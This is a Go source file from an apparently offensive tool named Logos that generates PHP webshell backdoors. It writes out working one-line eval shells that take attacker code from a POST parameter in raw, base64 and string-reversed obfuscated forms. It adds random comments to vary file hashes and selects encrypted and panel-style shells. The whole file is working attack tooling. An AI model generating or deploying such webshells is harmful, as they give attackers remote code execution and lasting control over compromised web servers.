// Package generator emits WebShell payload templates for Logos.
//
// Only PHP is supported in this release:
//   - kind=mini  : one-line shells (raw / base64 / obf), wire-compatible with
//     internal/payload mini_* clients.
//   - kind=logos : full AES-256-GCM shell implementing all payload operations.
//   - kind=full  : session-authenticated panel skeleton (tunnel.php).
package generator

import (
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"fmt"
	"regexp"
	"strings"
	"unicode/utf8"

	"logos/internal/model"
)

var paramRe = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]{0,32}$`)

// Generate renders shell source code matching the selected payload protocol.
func Generate(req model.GenRequest) (model.GenResult, error) {
	lang := strings.ToLower(strings.TrimSpace(req.Lang))
	if lang == "" {
		lang = "php"
	}
	switch lang {
	case "php":
	case "jsp", "aspx":
		return model.GenResult{}, errors.New("JSP/ASPX 生成器将在后续版本提供")
	default:
		return model.GenResult{}, fmt.Errorf("暂不支持的生成语言 %q（当前仅支持 PHP）", req.Lang)
	}

	kind := strings.ToLower(strings.TrimSpace(req.Kind))
	if kind == "" {
		kind = "mini"
	}
	switch kind {
	case "mini", "logos", "full":
	default:
		return model.GenResult{}, fmt.Errorf("不支持的生成类型 %q（可选 mini / logos / full）", req.Kind)
	}

	param := strings.TrimSpace(req.Param)
	if param == "" {
		param = "lgs"
	}
	if !paramRe.MatchString(param) {
		return model.GenResult{}, fmt.Errorf("参数名 %q 无效：须以字母或下划线开头，仅含字母、数字、下划线，长度 1-33", req.Param)
	}

	encode := strings.ToLower(strings.TrimSpace(req.Encode))
	if encode == "" {
		encode = "raw"
	}

	var (
		code     string
		filename string
		warnings []string
		err      error
	)

	switch kind {
	case "mini":
		switch encode {
		case "raw":
			filename = "shell.php"
		case "base64":
			filename = "shell_b64.php"
		case "obf":
			filename = "shell_obf.php"
		default:
			return model.GenResult{}, fmt.Errorf("不支持的编码方式 %q（可选 raw / base64 / obf）", req.Encode)
		}
		code, err = generateMini(param, encode, req.Comments, req.Minify)
		if err != nil {
			return model.GenResult{}, err
		}

	case "logos":
		if req.Password == "" {
			return model.GenResult{}, errors.New("logos 专用 Shell 必须设置密码（至少 6 位，建议 8 位以上）")
		}
		pwLen := utf8.RuneCountInString(req.Password)
		if pwLen < 6 {
			return model.GenResult{}, fmt.Errorf("logos 专用 Shell 密码长度至少 6 位（当前 %d 位，建议 8 位以上）", pwLen)
		}
		if pwLen < 8 {
			warnings = append(warnings, "密码长度不足 8 位，建议使用更强的密码")
		}
		code, err = generateLogos(req.Password, req.Comments, req.Minify)
		if err != nil {
			return model.GenResult{}, err
		}
		filename = "logos.php"

	case "full":
		pw := req.Password
		if pw == "" {
			pw = "change-me"
			warnings = append(warnings, "未设置面板密码，已使用默认密码 change-me，请在部署前修改")
		} else if pw == "change-me" {
			warnings = append(warnings, "正在使用默认密码 change-me，请在部署前修改")
		} else if utf8.RuneCountInString(pw) < 8 {
			warnings = append(warnings, "面板密码少于 8 位，建议使用更强的密码")
		}
		code, err = generateFull(pw, req.Comments)
		if err != nil {
			return model.GenResult{}, err
		}
		filename = "tunnel.php"
	}

	sum := sha256.Sum256([]byte(code))
	return model.GenResult{
		Code:     code,
		Filename: filename,
		Lang:     "php",
		Kind:     kind,
		Size:     len(code),
		SHA256:   hex.EncodeToString(sum[:]),
		Warnings: warnings,
	}, nil
}

// generateMini builds a one-line PHP shell whose wire decoding exactly matches
// the payload client's mini_raw / mini_base64 / mini_obf request encoding.
func generateMini(param, encode string, comments, minify bool) (string, error) {
	var stmt string
	switch encode {
	case "raw":
		stmt = fmt.Sprintf("@eval($_POST['%s']);", param)
	case "base64":
		stmt = fmt.Sprintf("@eval(base64_decode($_POST['%s']));", param)
	case "obf":
		// The client sends strrev(base64(code)); reversing then decoding recovers code.
		stmt = fmt.Sprintf("@eval(base64_decode(strrev($_POST['%s'])));", param)
	default:
		return "", fmt.Errorf("不支持的编码方式 %q", encode)
	}

	comment := ""
	if comments {
		hx, err := randomHex(3)
		if err != nil {
			return "", fmt.Errorf("生成随机注释失败: %w", err)
		}
		comment = "/* " + hx + " */"
	}

	var b strings.Builder
	b.WriteString("<?php")
	if minify {
		if comment != "" {
			b.WriteString(" " + comment + " ")
		} else {
			b.WriteString(" ")
		}
		b.WriteString(stmt)
		return b.String(), nil
	}
	b.WriteString("\n")
	if comment != "" {
		b.WriteString(comment + "\n")
	}
	b.WriteString(stmt + "\n")
	return b.String(), nil
}

// phpSingleQuote escapes a value for embedding inside PHP single quotes.
func phpSingleQuote(s string) string {
	s = strings.ReplaceAll(s, `\`, `\\`)
	s = strings.ReplaceAll(s, `'`, `\'`)
	return s
}

func randomHex(nBytes int) (string, error) {
	buf := make([]byte, nBytes)
	if _, err := rand.Read(buf); err != nil {
		return "", err
	}
	return hex.EncodeToString(buf), nil
}

// minifyPHP collapses whitespace outside PHP strings and block comments to a
// single space, joining lines without altering string literals, escapes or
// comment text. The templates never use // or # comments or heredocs.
func minifyPHP(src string) string {
	var out strings.Builder
	out.Grow(len(src))
	i, n := 0, len(src)
	pendingSpace := false
	flushSpace := func() {
		if pendingSpace {
			out.WriteByte(' ')
			pendingSpace = false
		}
	}
	for i < n {
		c := src[i]
		switch {
		case c == ' ' || c == '\t' || c == '\r' || c == '\n':
			if out.Len() > 0 {
				pendingSpace = true
			}
			i++
		case c == '\'' || c == '"':
			flushSpace()
			quote := c
			out.WriteByte(c)
			i++
			for i < n {
				ch := src[i]
				out.WriteByte(ch)
				i++
				if ch == '\\' && i < n {
					out.WriteByte(src[i])
					i++
					continue
				}
				if ch == quote {
					break
				}
			}
		case c == '/' && i+1 < n && src[i+1] == '*':
			flushSpace()
			start := i
			i += 2
			for i+1 < n && !(src[i] == '*' && src[i+1] == '/') {
				i++
			}
			if i+1 < n {
				i += 2
			} else {
				i = n
			}
			out.WriteString(src[start:i])
		case c == '/' && i+1 < n && src[i+1] == '/':
			i += 2
			for i < n && src[i] != '\n' {
				i++
			}
			if out.Len() > 0 {
				pendingSpace = true
			}
		default:
			flushSpace()
			out.WriteByte(c)
			i++
		}
	}
	return strings.TrimSpace(out.String())
}
